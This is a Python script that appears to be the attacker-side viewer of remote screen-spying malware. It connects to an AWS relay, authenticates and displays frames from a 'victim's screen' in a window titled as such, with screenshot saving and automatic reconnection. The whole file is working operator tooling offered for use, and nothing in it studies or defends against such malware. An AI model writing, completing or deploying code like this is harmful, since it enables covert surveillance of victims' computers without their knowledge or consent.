#!/usr/bin/env python3
"""
Parrot Viewer - Connects to AWS relay and displays victim's screen
"""

import socket
import cv2
import numpy as np
import struct
import time
import sys
import os

def recv_exact(sock, size):
    data = b''
    while len(data) < size:
        chunk = sock.recv(size - len(data))
        if not chunk:
            return None
        data += chunk
    return data

# === CONFIGURATION - CHANGE THIS ===
AWS_IP = '...'  # Your AWS IP - CHANGE THIS
AWS_PORT =  49851 # Viewer port (must match relay server)

def connect_and_view():
    """Connect to relay and display screen"""
    print("="*50)
    print("REMOTE DESKTOP VIEWER")
    print("="*50)
    print(f"[+] AWS Relay: {AWS_IP}:{AWS_PORT}")
    print("[+] Controls:")
    print("[+]   'q' - Quit")
    print("[+]   's' - Save screenshot")
    print("[+]   'f' - Toggle fullscreen")
    print()
    
    fullscreen = False
    
    while True:  # Auto-reconnect loop
        try:
            # Connect to relay
            print(f"[+] Connecting to AWS relay...")
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(30)
            sock.connect((AWS_IP, AWS_PORT))

            sock.send(b"...")
            response = sock.recv(1024)
            
            if response != b"AUTH_OK":
                 print("[-] Authentication failed")
                 sock.close()
                 exit()
                 
            print("[+] Authenticated successfully")
            
            frame_count = 0
            fps = 0
            last_time = time.time()
            
            while True:
                try:
                    # Receive frame size (4 bytes)
                    sock.settimeout(10.0)

                    size_data = recv_exact(sock, 4)
                    if not size_data:
                        print("[-] Connection closed")
                        break
                    size = struct.unpack('!I', size_data)[0]
                    data = recv_exact(sock, size)
                    if not data:
                        break
                    
                    # Calculate FPS
                    now = time.time()
                    fps = 1.0 / (now - last_time)
                    last_time = now
                    
                    # Decode image
                    frame = cv2.imdecode(np.frombuffer(data, np.uint8), cv2.IMREAD_COLOR)
                    
                    if frame is not None:
                        # Get frame dimensions
                        h, w = frame.shape[:2]
                        
                        # Add info to frame
                        cv2.putText(frame, f"FPS: {fps:.1f}", (10, 30), 
                                   cv2.FONT_HERSHEY_SIMPLEX, 1, (0, 255, 0), 2)
                        cv2.putText(frame, f"Frame: {frame_count}", (10, 60),
                                   cv2.FONT_HERSHEY_SIMPLEX, 0.7, (0, 255, 0), 2)
                        cv2.putText(frame, f"Size: {size/1024:.1f} KB", (10, 90),
                                   cv2.FONT_HERSHEY_SIMPLEX, 0.7, (0, 255, 0), 2)
                        cv2.putText(frame, f"Resolution: {w}x{h}", (10, 120),
                                   cv2.FONT_HERSHEY_SIMPLEX, 0.7, (0, 255, 0), 2)
                        
                        # Show frame
                        cv2.imshow("Remote Desktop - Victim Screen", frame)
                        
                        # Print status every 30 frames
                        if frame_count % 30 == 0:
                            print(f"[+] Frame {frame_count} - {size/1024:.1f} KB - {fps:.1f} FPS")
                        
                        frame_count += 1
                    else:
                        print(f"[-] Failed to decode frame {frame_count}")
                        continue
                    
                    # Handle keyboard input
                    key = cv2.waitKey(1) & 0xFF
                    if key == ord('q'):
                        print("\n[+] Quitting...")
                        return
                    elif key == ord('s'):
                         save_dir = os.path.join(os.path.expanduser("~"), "Downloads")
                         os.makedirs(save_dir, exist_ok=True)
                         filename = os.path.join(save_dir,f"screenshot_{frame_count}.jpg")
                         if frame is not None:
                              cv2.imwrite(filename, frame)
                              print(f"[+] Saved {filename}")
                    elif key == ord('f'):
                        fullscreen = not fullscreen
                        if fullscreen:
                            cv2.setWindowProperty("Remote Desktop - Victim Screen", 
                                                 cv2.WND_PROP_FULLSCREEN, 
                                                 cv2.WINDOW_FULLSCREEN)
                        else:
                            cv2.setWindowProperty("Remote Desktop - Victim Screen", 
                                                 cv2.WND_PROP_FULLSCREEN, 
                                                 cv2.WINDOW_NORMAL)
                        
                except socket.timeout:
                    print("[-] Timeout - reconnecting...")
                    break
                except Exception as e:
                    print(f"[-] Error: {e}")
                    break
                    
        except KeyboardInterrupt:
            print("\n[+] Quitting...")
            break
        except ConnectionRefusedError:
            print("[-] Connection refused - is relay server running?")
            print("[+] Retrying in 5 seconds...")
            time.sleep(5)
        except Exception as e:
            print(f"[-] Connection error: {e}")
            print("[+] Retrying in 5 seconds...")
            time.sleep(5)
        finally:
            try:
                sock.close()
            except:
                pass
    
    cv2.destroyAllWindows()
    print("[+] Viewer closed")

if __name__ == "__main__":
    connect_and_view()